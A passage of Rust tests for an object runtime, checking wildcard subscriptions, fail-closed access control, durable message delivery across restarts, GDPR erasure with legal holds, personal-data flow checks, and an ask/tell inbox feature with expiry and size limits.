    this.text = text
    this.internalNote = note
  }
}
@server @read("owner") object Secret {
  @pii("other", "ops") body: string = ""
}
object View {
  last: string[] = []
  listTopic(prefix: string): string[] {
    this.last = Note.all(prefix).map(n => n.id)
    return this.last
  }
  listAll(): string[] {
    return Note.all().map(n => n.id)
  }
}
"#;
    // 1. Device-side prefix subscription emits Class/prefix* once, skips covered prefixes,
    //    subscribes to disjoint prefixes, and filters synced replicas cleanly.
    let (mut dev, _) = boot_with(src, Shared::default(), 100.0);
    let out1 = dev.handle(
        101.0,
        Input::Call { object: "View/v".into(), method: "listTopic".into(), args: vec![json!("studio:")], reply: Some(1), call: None, caller: None },
    );
    assert!(
        out1.iter().any(|o| matches!(o, Output::Subscribe { object, seq: 0 } if object == "Note/studio:*")),
        "expected Note/studio:* subscribe in {out1:?}"
    );
    assert_eq!(reply(&out1).unwrap(), json!([]));

    // Calling again with same or narrower prefix does NOT emit another Subscribe.
    let out_dup = dev.handle(
        102.0,
        Input::Call { object: "View/v".into(), method: "listTopic".into(), args: vec![json!("studio:")], reply: Some(2), call: None, caller: None },
    );
    assert!(!out_dup.iter().any(|o| matches!(o, Output::Subscribe { .. })));
    let out_sub = dev.handle(
        103.0,
        Input::Call { object: "View/v".into(), method: "listTopic".into(), args: vec![json!("studio:sub:")], reply: Some(3), call: None, caller: None },
    );
    assert!(!out_sub.iter().any(|o| matches!(o, Output::Subscribe { .. })), "broader studio:* covers studio:sub:*");

    // Disjoint prefix subscribes separately.
    let out_other = dev.handle(
        104.0,
        Input::Call { object: "View/v".into(), method: "listTopic".into(), args: vec![json!("other:")], reply: Some(4), call: None, caller: None },
    );
    assert!(out_other.iter().any(|o| matches!(o, Output::Subscribe { object, seq: 0 } if object == "Note/other:*")));

    // Sync objects from both rooms; each prefix query returns only its topic.
    for (k, txt, seq) in [("Note/studio:2", "two", 2), ("Note/other:1", "eve", 3), ("Note/studio:1", "one", 1)] {
        dev.handle(105.0, Input::Sync { object: k.into(), state: json!({ "text": txt }), seq: Some(seq) });
    }
    assert_eq!(call(&mut dev, 106.0, "View/v", "listTopic", json!(["studio:"])).unwrap(), json!(["studio:1", "studio:2"]));
    assert_eq!(call(&mut dev, 107.0, "View/v", "listTopic", json!(["other:"])).unwrap(), json!(["other:1"]));

    // Calling broad Note.all() subscribes to Note/* and returns all 3.
    let out_all = dev.handle(
        108.0,
        Input::Call { object: "View/v".into(), method: "listAll".into(), args: vec![], reply: Some(5), call: None, caller: None },
    );
    assert!(out_all.iter().any(|o| matches!(o, Output::Subscribe { object, seq: 0 } if object == "Note/*")));
    assert_eq!(reply(&out_all).unwrap(), json!(["other:1", "studio:1", "studio:2"]));

    // Invalid prefix or wildcard ID is rejected.
    assert!(call(&mut dev, 109.0, "View/v", "listTopic", json!(["bad*prefix"])).is_err());
    assert!(call(&mut dev, 110.0, "View/v", "listTopic", json!(["bad/prefix"])).is_err());

    // 2. Server-side changed_since, field hiding, and fail-closed wildcard access control.
    let (mut srv, _) = boot_as(src, Shared::default(), 200.0, true);
    assert!(call(&mut srv, 201.0, "Note/bad*id", "set", json!(["x", "y"])).is_err(), "concrete id cannot contain *");
    call(&mut srv, 202.0, "Note/studio:1", "set", json!(["hi", "secret-1"])).unwrap();
    call(&mut srv, 203.0, "Note/other:1", "set", json!(["yo", "secret-2"])).unwrap();
    call(&mut srv, 204.0, "Note/studio:2", "set", json!(["hi2", "secret-3"])).unwrap();

    let catch_up = srv.changed_unless(&["Note/studio:*".into()], |_, _| false);
    let keys_and_seqs: Vec<(String, u64)> = catch_up
        .iter()
        .filter_map(|o| match o {
            Output::Changed { object, seq, .. } => Some((object.clone(), *seq)),
            _ => None,
        })
        .collect();
    assert_eq!(keys_and_seqs.len(), 2);
    assert_eq!(keys_and_seqs[0].0, "Note/studio:1");
    assert_eq!(keys_and_seqs[1].0, "Note/studio:2");
    assert!(keys_and_seqs[0].1 < keys_and_seqs[1].1);

    // Per-field @read("staff") stays hidden for non-staff callers even on topic objects.
    let anon = Caller::Remote { id: "".into(), roles: vec![] };
    for o in &catch_up {
        if let Output::Changed { object, state, .. } = o {
            let hidden = srv.hidden_from(object, state, Some(&anon));
            assert!(!hidden.is_empty(), "staff-only field must be masked on {object}");
        }
    }

    // Fail-closed access control on wildcards:
    let ana = Caller::Remote { id: "user:ana".into(), roles: vec![] };
    assert!(srv.may_read("Note/studio:*", &anon).is_ok());
    assert!(srv.may_read("Secret/user:ana*", &ana).is_err(), "@read(owner) must never allow wildcards");
    assert!(srv.may_read("Note/studio:**", &anon).is_err());
    assert!(srv.may_read("Note/*studio", &anon).is_err());
    assert!(srv.may_read("Note/a/b*", &anon).is_err());

    // Input::Call refuses wildcards (403); Input::Get returns 400 on readable wildcard and 403 on forbidden wildcard.
    let call_wild = srv.handle(
        205.0,
        Input::Call { object: "Note/studio:*".into(), method: "set".into(), args: vec![json!("a"), json!("b")], reply: Some(10), call: None, caller: Some(anon.clone()) },
    );
    assert!(matches!(call_wild.first(), Some(Output::Reply { status: Some(403), .. })));
    let get_wild_ok = srv.handle(206.0, Input::Get { object: "Note/studio:*".into(), reply: Some(11), caller: Some(anon) });
    assert!(matches!(get_wild_ok.first(), Some(Output::Reply { status: Some(400), .. })));
    let get_wild_forbid = srv.handle(207.0, Input::Get { object: "Secret/user:ana*".into(), reply: Some(12), caller: Some(ana) });
    assert!(matches!(get_wild_forbid.first(), Some(Output::Reply { status: Some(403), .. })));

    // Flow check: unrevealed PII cannot be used as a topic prefix.
    let pii_prefix = r#"
@server @read("anyone") object Tag { id2: string = "" }
@server @read("owner") object User {
  @pii("contact", "ops") email: string = ""
  @allow("owner") find(): any { return Tag.all(this.email) }
}
"#;
    assert!(errors(pii_prefix).contains("topic prefix"));
}

#[test]
fn durable_cross_object_deliver_commits_atomically_and_survives_restarts() {
    let src = r#"
@server @read("anyone") object AuditLog {
  events: any[] = []
  fails: number = 0

  record(from: string, who: string, note: string) {
    this.events.push({ from, who, note })
  }

  bad() {
    this.fails += 1
    throw new Error("boom in target")
  }
}

@server @read("anyone") object Order {
  status: string = "new"
  amount: number = 0

  @invariant nonNeg(): boolean { return this.amount >= 0 }

  @allow("signedIn") @exclusive place(amount: number, failAfter: boolean, badAmount: boolean) {
    this.status = "placed"
    this.amount = badAmount ? -10 : amount
    this.emit("queued", { amount })
    this.deliver(AuditLog.get("main"), "record", this.id, caller.id, `placed:${amount}`)
    this.deliver(AuditLog.get("main"), "bad")
    if (failAfter) { throw new Error("abort sender") }
  }

  @allow("signedIn") placeAndDelete(amount: number) {
    this.status = "ephemeral"
    this.deliver(AuditLog.get("main"), "record", this.id, caller.id, `ephemeral:${amount}`)
    this.delete()
  }
}

@server @read("anyone") object Relay {
  log: string[] = []
  @allow("signedIn") hop1() {
    this.log.push("1")
    this.deliver(Relay.get("b"), "hop2", caller.id)
  }
  hop2(who: string) {
    this.log.push(`2:${who}`)
    this.deliver(Relay.get("c"), "hop3", who)
  }
  hop3(who: string) {
    this.log.push(`3:${who}`)
  }
}
"#;
    let store = Flaky::default();
    let (mut rt, _) = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(1000.0, 7) }).unwrap();
    let ana = who("user:ana", &[]);

    // 1. Rollback on sender throw & @invariant failure: nothing committed, zero deliveries.
    assert!(call_as(&mut rt, 1001.0, "Order/o1", "place", json!([25, true, false]), ana.clone()).is_err());
    assert!(call_as(&mut rt, 1002.0, "Order/o1", "place", json!([25, false, true]), ana.clone()).is_err());
    assert_eq!(state(&mut rt, 1003.0, "Order/o1")["status"], json!("new"));
    assert_eq!(state(&mut rt, 1003.0, "AuditLog/main")["events"], json!([]));

    // 2. Rollback when the message fails to save on disk: 503, sender state & emit rolled back!
    call_as(&mut rt, 1004.0, "Order/o1", "place", json!([10, false, false]), ana.clone()).unwrap();
    assert_eq!(state(&mut rt, 1005.0, "Order/o1")["amount"], json!(10));
    assert_eq!(state(&mut rt, 1005.0, "AuditLog/main")["events"].as_array().unwrap().len(), 1);
    *store.3.borrow_mut() = "tj:message/".into();
    let disk_err = call_as(&mut rt, 1006.0, "Order/o1", "place", json!([99, false, false]), ana.clone()).unwrap_err();
    assert_eq!(disk_err.0, Some(503));
    store.3.borrow_mut().clear();
    assert_eq!(state(&mut rt, 1007.0, "Order/o1")["amount"], json!(10), "disk failure on the message rolled back sender");
    assert_eq!(state(&mut rt, 1007.0, "AuditLog/main")["events"].as_array().unwrap().len(), 1);

    // 3. Target error inside AuditLog.bad() does NOT roll back Order/o1 and does NOT retry forever.
    let ok_out = rt.handle(
        1008.0,
        Input::Call { object: "Order/o2".into(), method: "place".into(), args: json!([42, false, false]).as_array().unwrap().clone(), reply: Some(50), call: None, caller: ana.clone() },
    );
    assert!(reply(&ok_out).is_ok());
    assert!(ok_out.iter().any(|o| matches!(o, Output::Ran { object, method, by, caller: Some(c), ok: true, .. } if object == "AuditLog/main" && method == "record" && by == "message" && c == "user:ana")));
    assert!(ok_out.iter().any(|o| matches!(o, Output::Ran { object, method, by, ok: false, .. } if object == "AuditLog/main" && method == "bad" && by == "message")));
    assert_eq!(state(&mut rt, 1009.0, "Order/o2")["amount"], json!(42));
    // Subsequent tick must NOT re-deliver AuditLog.bad().
    let tick_after = rt.handle(1010.0, Input::Tick);
    assert!(!tick_after.iter().any(|o| matches!(o, Output::Error { message, .. } if message.contains("boom in target"))));

    // 4. Sender calling this.delete() after this.deliver(...) still delivers the message.
    call_as(&mut rt, 1011.0, "Order/ephem", "placeAndDelete", json!([77]), ana.clone()).unwrap();
    assert_eq!(state(&mut rt, 1012.0, "Order/ephem")["status"], json!("new"));
    let evs = state(&mut rt, 1012.0, "AuditLog/main")["events"].as_array().unwrap().clone();
    assert_eq!(evs.last().unwrap()["note"], json!("ephemeral:77"));

    // 5. Crash / restart survival: chained Relay/a.hop1 -> Relay/b.hop2 -> Relay/c.hop3.
    // hop1 runs and fire_timers delivers hop2, which persists hop3 for next tick.
    let hop_out = rt.handle(
        2000.0,
        Input::Call { object: "Relay/a".into(), method: "hop1".into(), args: vec![], reply: Some(60), call: None, caller: ana.clone() },
    );
    assert!(reply(&hop_out).is_ok());
    assert!(
        hop_out.iter().any(|o| matches!(o, Output::Ran { object, method, by, ok: true, .. } if object == "Relay/b" && method == "hop2" && by == "message")),
        "hop2 should execute in the first turn's timer flush: {hop_out:?}"
    );
    assert!(
        !hop_out.iter().any(|o| matches!(o, Output::Ran { object, .. } if object == "Relay/c")),
        "hop3 must remain queued for the next tick: {hop_out:?}"
    );
    let b_raw = store.0.0.borrow().data.get("Relay/b").cloned().expect("Relay/b stored");
    let b_state: serde_json::Value = serde_json::from_str(&b_raw).unwrap();
    assert_eq!(b_state["state"]["log"], json!(["2:user:ana"]));
    assert!(!store.0.0.borrow().data.contains_key("Relay/c"), "Relay/c untouched before reboot");
    assert!(matches!(&store.0.messages()[..], [m] if m.contains("hop3")), "hop3 persisted");

    // Reboot fresh Runtime over the same store and tick -> hop3 executes cleanly!
    let (mut restarted, boot_out) = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(2005.0, 7) }).unwrap();
    assert!(matches!(boot_out.last(), Some(Output::Wake { at: Some(_) })));
    let after_boot_tick = restarted.handle(2005.0, Input::Tick);
    assert!(after_boot_tick.iter().any(|o| matches!(o, Output::Ran { object, method, by, caller: Some(c), ok: true, .. } if object == "Relay/c" && method == "hop3" && by == "message" && c == "user:ana")));
    assert_eq!(state(&mut restarted, 2006.0, "Relay/c")["log"], json!(["3:user:ana"]));
    assert!(store.0.messages().is_empty());

    // 6. GDPR erase_subject drops pending durable messages for erased subject while keeping others/held.
    let pii_src = r#"
@server @read("owner") object Account {
  @pii("contact", "account") email: string = ""
  @allow("owner") setEmail(e: string) { this.email = e }
  @allow("owner") triggerChain() {
    this.deliver(Bridge.get("main"), "step", caller.id)
  }
}
@server @read("owner") @legalHold("7d") object Held {
  @pii("financial", "tax") taxId: string = ""
  pings: number = 0
  @allow("owner") setTax(t: string) { this.taxId = t }
  ping() { this.pings += 1 }
}
@server @read("anyone") object Bridge {
  seen: string[] = []
  step(who: string) {
    this.deliver(Sink.get("main"), "log", who)
    this.deliver(Held.get(who), "ping")
  }
  markPublic(id: string) {
    this.deliver(PublicRoom.get(id), "touch")
  }
}
@server @read("anyone") object Sink {
  items: string[] = []
  log(who: string) { this.items.push(who) }
}
@server @read("anyone") object PublicRoom {
  hits: number = 0
  touch() { this.hits += 1 }
}
"#;
    let pstore = Shared::default();
    let (mut prt, _) = boot_as(pii_src, pstore.clone(), 3000.0, true);
    call_as(&mut prt, 3001.0, "Account/user:ana", "setEmail", json!(["ana@example.com"]), who("user:ana", &[])).unwrap();
    call_as(&mut prt, 3002.0, "Held/user:ana", "setTax", json!(["TX1"]), who("user:ana", &[])).unwrap();
    call_as(&mut prt, 3003.0, "Account/user:bo", "setEmail", json!(["bo@example.com"]), who("user:bo", &[])).unwrap();
    call_as(&mut prt, 3004.0, "Account/user:ana", "triggerChain", json!([]), who("user:ana", &[])).unwrap();
    // Both Sink/main.log("user:ana") and Held/user:ana.ping are queued right now.
    let pre_erase_msgs = pstore.messages().join("\n");
    assert!(pre_erase_msgs.contains("Sink/main") && pre_erase_msgs.contains("Held/user:ana"), "{pre_erase_msgs}");
    prt.erase_subject("user:ana", None).unwrap();
    let post_erase_msgs = pstore.messages().join("\n");
    assert!(!post_erase_msgs.contains("Sink/main"), "non-held pending message for erased subject dropped: {post_erase_msgs}");
    assert!(post_erase_msgs.contains("Held/user:ana"), "@legalHold target pending message kept: {post_erase_msgs}");
    prt.handle(3005.0, Input::Tick);
    assert_eq!(state(&mut prt, 3006.0, "Sink/main")["items"], json!([]), "ana's Sink message was pruned");
    let held: serde_json::Value = serde_json::from_str(pstore.0.borrow().data.get("Held/user:ana").expect("Held/user:ana stored")).unwrap();
    assert_eq!(held["state"]["pings"], json!(1), "held target still received ping");
    // Unrelated subject's pending message survives erase_subject("user:ana", None).
    call_as(&mut prt, 3008.0, "Account/user:bo", "triggerChain", json!([]), who("user:bo", &[])).unwrap();
    prt.erase_subject("user:ana", None).unwrap();
    prt.handle(3009.0, Input::Tick);
    assert_eq!(state(&mut prt, 3010.0, "Sink/main")["items"], json!(["user:bo"]), "bo's pending message survived ana erasure");
    // Non-personal class with id == "user:ana" queued by another user survives erase_subject("user:ana", None).
    call(&mut prt, 3011.0, "Bridge/main", "markPublic", json!(["user:ana"])).unwrap();
    prt.erase_subject("user:ana", None).unwrap();
    prt.handle(3012.0, Input::Tick);
    assert_eq!(state(&mut prt, 3013.0, "PublicRoom/user:ana")["hits"], json!(1), "non-personal class message kept on subject erasure");

    // 7. Compile-time typeck, runtime sender @server guard, and privacy flow checks for this.deliver(...).
    let local_err = errors("object Local { f() { this.deliver(Local.get(\"x\"), \"f\") } }");
    assert!(local_err.contains("deliver() is only available inside non-@invariant @server"), "{local_err}");
    let mut rt_non_srv_prog = compile("@server @read(\"anyone\") object S { f() { this.deliver(T.get(\"x\"), \"p\") } }\n@server @read(\"anyone\") object T { n: number = 0; p() { this.n += 1 } }").unwrap();
    rt_non_srv_prog.objects[0].server = false;
    let (mut non_srv_rt, _) = Runtime::boot(rt_non_srv_prog, Box::new(Shared::default()), Options { server: true, render: false, ..Options::new(4000.0, 7) }).unwrap();
    let rt_non_srv_err = call(&mut non_srv_rt, 4001.0, "S/s", "f", json!([])).unwrap_err();
    assert!(rt_non_srv_err.contains("only available inside @server objects"), "{rt_non_srv_err}");
    let nullable_ok = errors("@server object B { p() {} }\n@server object A { f() { const t: B | null = B.get(\"x\"); if (t !== null) { this.deliver(t, \"p\") } } }");
    assert_eq!(nullable_ok, "");
    let inv_err = errors("@server object A { @invariant ok(): boolean { this.deliver(A.get(\"x\"), \"p\"); return true } p() {} }");
    assert!(inv_err.contains("deliver() is only available inside non-@invariant @server"), "{inv_err}");
    let non_this = errors("@server object A { f() { A.get(\"x\").deliver(A.get(\"y\"), \"p\") } p() {} }");
    assert!(non_this.contains("this.deliver"), "{non_this}");
    let target_local = errors("object L { p() {} }\n@server object A { f() { this.deliver(L.get(\"x\"), \"p\") } }");
    assert!(target_local.contains("must be declared with @server"), "{target_local}");
    let non_lit = errors("@server object A { f(m: string) { this.deliver(A.get(\"x\"), m) } p() {} }");
    assert!(non_lit.contains("string literal method name"), "{non_lit}");
    let priv_err = errors("@server object B { private p() {} }\n@server object A { f() { this.deliver(B.get(\"x\"), \"p\") } }");
    assert!(priv_err.contains("private to B"), "{priv_err}");
    let arg_err = errors("@server object B { p(n: number) {} }\n@server object A { f() { this.deliver(B.get(\"x\"), \"p\", \"wrong\") } }");
    assert!(arg_err.contains("expected number") || arg_err.contains("got string"), "{arg_err}");

    let flow_unrevealed = r#"
@server @read("anyone") object Sink { put(e: string) {} }
@server @read("owner") object User {
  @pii("contact", "ops") email: string = ""
  @allow("owner") f() { this.deliver(Sink.get("s"), "put", this.email) }
}
"#;
    assert!(errors(flow_unrevealed).contains("durable message's arguments"));

    let flow_revealed = r#"
const lawfulBasis = { ops: "legitimate-interest" }
@server @read("anyone") object Sink {
  async fwd(e: string) { await fetch("https://audit.example/log", { method: "POST", body: e }) }
}
@server @read("owner") object User {
  @pii("contact", "ops") email: string = ""
  @allow("owner") f() { this.deliver(Sink.get("s"), "fwd", reveal(this.email, "ops")) }
}
"#;
    assert_eq!(errors(flow_revealed), "");
    let facts = tj_core::facts(flow_revealed);
    assert_eq!(facts.reveals.len(), 1);
    assert_eq!(facts.transfers.len(), 1);
}


const ASKING: &str = r#"import { ask, askState, tell, post, Answer } from "tj:ask"
@server @read("anyone") object Order {
  status: string = "new"
  price: number = 0
  asked: string = ""
  by: string = ""
  link: any = { url: "https://example.com/1" }

  @allow("staff") request(to: string, ttl: number, data: any) {
    this.status = "asking"
    this.asked = ask(to, "50 chairs by Friday?", data, ttl, this, "answered")
  }
  answered(a: Answer) {
    this.status = a.decision
    this.by = a.from
    if (a.data !== null) { this.price = a.data.price }
  }
  @allow("signedIn") plain(to: string, summary: string): string { return ask(to, summary, null, 60000) }
  @allow("staff") wrong(method: string) { this.status = "asking"; ask("user:bo", "Hm?", null, 60000, this, method) }
  @allow("staff") noObject() { ask("user:bo", "Hm?", null, 60000, "Order/o1", "answered") }
  @allow("staff") notify(people: string[], summary: string, data: any) { tell(people, summary, data) }
  @allow("staff") notifyOwn() { tell(["user:bo"], "Here", this.link); this.link.url = "changed" }
  @allow("staff") announce(summary: string) { post("news", summary) }
  @allow("anyone") find(id: string): any { return askState(id) }
  private hidden(a: Answer) { this.status = "leaked" }
}
"#;

fn asking(store: &Shared, now: f64) -> Runtime {
    // The size cap servers run with.
    let mut rt = Runtime::boot(compile(ASKING).unwrap(), Box::new(store.clone()), Options { server: true, render: false, max_object_bytes: 262_144, ..Options::new(now, 7) }).unwrap().0;
    rt.handle(now, Input::Entropy { bytes: "ab".repeat(32) });
    rt
}

#[test]
fn an_ask_is_answered_once_by_the_person_asked_and_survives_restarts() {
    let (sam, bo, eve) = (who("key:sam", &["staff"]), who("user:bo", &[]), who("user:eve", &[]));
    let store = Shared::default();
    let mut rt = asking(&store, 0.0);
    call_as(&mut rt, 1.0, "Order/o1", "request", json!(["user:bo", 60000, { "qty": 50 }]), sam.clone()).unwrap();
    let id = state(&mut rt, 2.0, "Order/o1")["asked"].as_str().unwrap().to_string();
    assert_eq!(call_as(&mut rt, 2.0, "Order/o1", "find", json!([id]), who("", &[])).unwrap(), json!("pending"));
    assert_eq!(state(&mut rt, 2.0, "AskInbox/user:bo")["list"], json!([{ "id": id, "from": "key:sam", "summary": "50 chairs by Friday?", "data": { "qty": 50 }, "at": 1, "until": 60001 }]));

    // The answer reaches an object it was saved by name for, in a runtime that never saw the ask.
    let mut rt = asking(&store, 3.0);
    let answer = json!([id, "yes", " from noon ", { "price": 900 }]);
    assert_eq!(call_as(&mut rt, 4.0, "AskInbox/user:bo", "respond", answer.clone(), eve.clone()).unwrap_err().0, Some(403));
    assert!(call_as(&mut rt, 4.0, "AskInbox/user:eve", "respond", answer.clone(), eve.clone()).unwrap_err().1.contains("no longer waiting"));
    assert!(call_as(&mut rt, 4.0, "AskInbox/user:bo", "respond", json!([id, "maybe", "", null]), bo.clone()).unwrap_err().1.contains("yes, no or abstain"));
    call_as(&mut rt, 5.0, "AskInbox/user:bo", "respond", answer.clone(), bo.clone()).unwrap();
    let order = state(&mut rt, 6.0, "Order/o1");
    assert_eq!((&order["status"], &order["price"], &order["by"]), (&json!("yes"), &json!(900), &json!("user:bo")));
    let answers = state(&mut rt, 6.0, "AnswerInbox/key:sam");
    assert_eq!(answers["list"], json!([{ "ask": id, "from": "user:bo", "summary": "50 chairs by Friday?", "decision": "yes", "message": "from noon", "data": { "price": 900 }, "at": 5 }]));
    assert_eq!(answers["waiting"], json!([]));
    assert_eq!(state(&mut rt, 6.0, "AskInbox/user:bo")["list"], json!([]));
    assert_eq!(call_as(&mut rt, 6.0, "Order/o1", "find", json!([id]), who("", &[])).unwrap(), json!("yes"));

    // Once only, and the timer is gone.
    assert!(call_as(&mut rt, 7.0, "AskInbox/user:bo", "respond", json!([id, "no", "", null]), bo.clone()).unwrap_err().1.contains("no longer waiting"));
    rt.handle(70_000.0, Input::Tick);
    assert_eq!(state(&mut rt, 70_001.0, "Order/o1")["status"], json!("yes"));

    for decision in ["no", "abstain"] {
        let id = call_as(&mut rt, 71_000.0, "Order/o2", "plain", json!(["user:bo", "Van free?"]), eve.clone()).unwrap();
        call_as(&mut rt, 71_001.0, "AskInbox/user:bo", "respond", json!([id, decision, null, null]), bo.clone()).unwrap();
        assert_eq!(call_as(&mut rt, 71_002.0, "Order/o2", "find", json!([id]), who("", &[])).unwrap(), json!(decision));
    }
    assert_eq!(state(&mut rt, 71_003.0, "AnswerInbox/user:eve")["list"].as_array().unwrap().len(), 2);
    assert_eq!(call_as(&mut rt, 71_004.0, "Order/o1", "find", json!(["nothing"]), who("", &[])).unwrap(), Json::Null);
}

#[test]
fn an_ask_left_alone_expires_and_refuses_a_late_answer() {
    let (sam, bo) = (who("key:sam", &["staff"]), who("user:bo", &[]));
    let store = Shared::default();
    let mut rt = asking(&store, 0.0);
    call_as(&mut rt, 1.0, "Order/o1", "request", json!(["user:bo", 60000, null]), sam.clone()).unwrap();
    let id = state(&mut rt, 2.0, "Order/o1")["asked"].clone();

    // Late by the clock, before the timer has run: the server was down.
    let mut late = asking(&Shared(Rc::new(RefCell::new(store.0.borrow().clone()))), 60_001.0);
    assert!(call_as(&mut late, 60_001.0, "AskInbox/user:bo", "respond", json!([id, "yes", "", null]), bo.clone()).unwrap_err().1.contains("no longer waiting"));

    let mut rt = asking(&store, 3.0);
    rt.handle(60_002.0, Input::Tick);
    rt.handle(60_003.0, Input::Tick);
    assert_eq!(state(&mut rt, 60_004.0, "Order/o1")["status"], json!("expired"));
    let answers = state(&mut rt, 60_004.0, "AnswerInbox/key:sam")["list"].clone();
    assert_eq!((&answers[0]["decision"], &answers[0]["from"], &answers[0]["summary"]), (&json!("expired"), &json!("user:bo"), &json!("50 chairs by Friday?")));
    assert_eq!(state(&mut rt, 60_004.0, "AskInbox/user:bo")["list"], json!([]));
    assert_eq!(call_as(&mut rt, 60_005.0, "Order/o1", "find", json!([id]), who("", &[])).unwrap(), json!("expired"));
}

#[test]
fn tells_reach_everyone_listed_and_posts_wait_for_late_joiners() {
    let (sam, bo) = (who("key:sam", &["staff"]), who("user:bo", &[]));
    let mut rt = asking(&Shared::default(), 0.0);
    call_as(&mut rt, 1.0, "Order/o1", "notify", json!([["user:bo", "user:ana"], "Ready", { "link": "https://example.com" }]), sam.clone()).unwrap();
    for person in ["user:bo", "user:ana"] {
        let list = state(&mut rt, 2.0, &format!("NoteInbox/{person}"))["list"].clone();
        assert_eq!((&list[0]["from"], &list[0]["summary"], &list[0]["data"]), (&json!("key:sam"), &json!("Ready"), &json!({ "link": "https://example.com" })));
    }
    // What was sent is a copy: the sender's own record can change afterwards.
    call_as(&mut rt, 2.0, "Order/o1", "notifyOwn", json!([]), sam.clone()).unwrap();
    assert_eq!(state(&mut rt, 3.0, "NoteInbox/user:bo")["list"][1]["data"]["url"], json!("https://example.com/1"));
    call_as(&mut rt, 3.0, "Order/o1", "announce", json!(["Closed on Friday"]), sam.clone()).unwrap();
    let get = |rt: &mut Runtime, object: &str, caller| reply(&rt.handle(4.0, Input::Get { object: object.into(), reply: Some(1), caller }));
    assert_eq!(get(&mut rt, "NoteChannel/news", who("user:new", &[])).unwrap()["list"][0]["summary"], json!("Closed on Friday"));

    // Nobody else reads an inbox, and nothing but `respond` is open to the outside.
    assert!(get(&mut rt, "NoteChannel/news", who("", &[])).is_err());
    for inbox in ["AskInbox", "AnswerInbox", "NoteInbox"] {
        assert!(get(&mut rt, &format!("{inbox}/user:bo"), sam.clone()).is_err(), "{inbox}");
        assert!(get(&mut rt, &format!("{inbox}/user:bo"), bo.clone()).is_ok(), "{inbox}");
    }
    let item = json!([{ "id": "x", "from": "key:sam", "summary": "Pay me", "data": null, "at": 1 }]);
    for (object, method, args) in [
        ("NoteInbox/user:bo", "add", item.clone()),
        ("NoteChannel/news", "add", item.clone()),
        ("AnswerInbox/user:bo", "expect", json!(["x"])),
        ("AskInbox/user:bo", "take", json!(["x"])),
        ("AskRecord/x", "open", json!(["user:bo", "Pay me", null, 1000, null, ""])),
        ("AskRecord/x", "finish", json!(["user:bo", "user:bo", "yes", "", null])),
    ] {
        assert_eq!(call_as(&mut rt, 5.0, object, method, args, bo.clone()).unwrap_err().0, Some(403), "{object}.{method}");
    }
    assert!(get(&mut rt, "AskRecord/x", bo.clone()).is_err());
}

#[test]
fn asks_refuse_what_cannot_work_and_change_nothing() {
    let sam = who("key:sam", &["staff"]);
    let mut rt = asking(&Shared::default(), 0.0);
    // A callback that could never run fails the ask, not the answer.
    for (args, why) in [(json!(["nothing"]), "Order has no method 'nothing'"), (json!(["hidden"]), "'hidden' is private to Order")] {
        assert!(call_as(&mut rt, 1.0, "Order/o1", "wrong", args, sam.clone()).unwrap_err().1.contains(why));
    }
    // Only a live object: a name that came from data opens nothing.
    assert!(call_as(&mut rt, 1.0, "Order/o1", "noObject", json!([]), sam.clone()).unwrap_err().1.contains("goes to an @server object"));
    assert!(call_as(&mut rt, 1.0, "Order/o1", "request", json!(["user:bo", 10, null]), sam.clone()).unwrap_err().1.contains("1 second to 30 days"));
    assert!(call_as(&mut rt, 1.0, "Order/o1", "plain", json!(["user:bo", " "]), sam.clone()).unwrap_err().1.contains("Give a summary"));
    assert!(call_as(&mut rt, 1.0, "Order/o1", "plain", json!(["user:bo", "x".repeat(201)]), sam.clone()).unwrap_err().1.contains("at most 200"));
    // 4 KB counts bytes, not characters.
    for data in [json!("x".repeat(4095)), json!("\u{1F600}".repeat(1024))] {
        assert!(call_as(&mut rt, 1.0, "Order/o1", "notify", json!([["user:bo"], "Big", data]), sam.clone()).unwrap_err().1.contains("send a link"));
    }
    call_as(&mut rt, 1.0, "Order/o1", "notify", json!([["user:cy"], "Fits", "x".repeat(4094)]), sam.clone()).unwrap();
    assert_eq!(state(&mut rt, 2.0, "Order/o1")["status"], json!("new"));
    assert_eq!(state(&mut rt, 2.0, "AskInbox/user:bo")["list"], json!([]));
    assert_eq!(state(&mut rt, 2.0, "NoteInbox/user:bo")["list"], json!([]));

    let msg = |src: &str| errors(&format!("import {{ ask, tell, post }} from \"tj:ask\"\nconst lawfulBasis = {{ account: \"contract\" }}\n@server @read(\"owner\") object A {{\n  @pii(\"contact\", \"account\") email: string = \"\"\n  @allow(\"owner\") f() {{ {src} }}\n}}\n"));
    for use_of in ["ask(\"user:bo\", this.email, null, 60000)", "ask(\"user:bo\", \"Hi\", { e: this.email }, 60000)", "tell([\"user:bo\"], this.email)", "tell([\"user:bo\"], \"Hi\", this.email)", "post(\"news\", this.email)", "post(\"news\", \"Hi\", [this.email])"] {
        let revealed = use_of.replace("this.email", "reveal(this.email, \"account\")");
        for src in [use_of, &revealed] {
            let e = msg(src);
            // The error is at the app's own call, not inside the library.
            assert!(e.contains("demo/app.tj:5:") && e.contains("personal data cannot go in") && e.matches("error:").count() == 1, "{src}: {e}");
        }
    }
    // Choosing who to ask, and the object that gets the answer, is not sending its data.
    assert_eq!(msg("ask(\"user:bo\", \"Hi\", { id: this.id }, 60000, this, \"got\")\n }\n got(a: any) {"), "");
    let answer = errors("import { AskInbox } from \"tj:ask\"\nconst lawfulBasis = { account: \"contract\" }\n@server @read(\"owner\") object A {\n  @pii(\"contact\", \"account\") email: string = \"\"\n  @allow(\"owner\") f() { AskInbox.get(caller.id).respond(\"x\", \"yes\", \"\", this.email) }\n}\n");
    assert!(answer.contains("demo/app.tj:5:") && answer.contains("cannot go in `respond`") && answer.matches("error:").count() == 1, "{answer}");
    assert!(msg("tell([this.email], \"Hi\")").contains("write reveal"));
    assert_eq!(msg("tell([reveal(this.email, \"account\")], \"Hi\")"), "");
    assert!(errors("@server object A { f() { __callback(this, \"A/x\", \"f\") } }").contains("is for tj:ask"));
}

/// Lists filled to every limit, with the characters that take most room, fit the size an
/// object may have.
#[test]
fn full_inboxes_stay_under_the_object_size_limit() {
    let store = Shared::default();
    let mut rt = asking(&store, 0.0);
    let wide = "\u{1F600}".repeat(200);
    let escaped = "a".to_string() + &"\u{1}".repeat(198) + "a";
    let data = json!("\u{1F600}".repeat(1023));
    let person = |n: usize| format!("user:{}{n:03}", "\"".repeat(120));
    let bo = person(0);
    for n in 0..40 {
        let summary = if n % 2 == 0 { &wide } else { &escaped };
        call_as(&mut rt, 1.0, "Order/o1", "notify", json!([[bo], summary, data]), who(&person(n), &["staff"])).unwrap();
    }
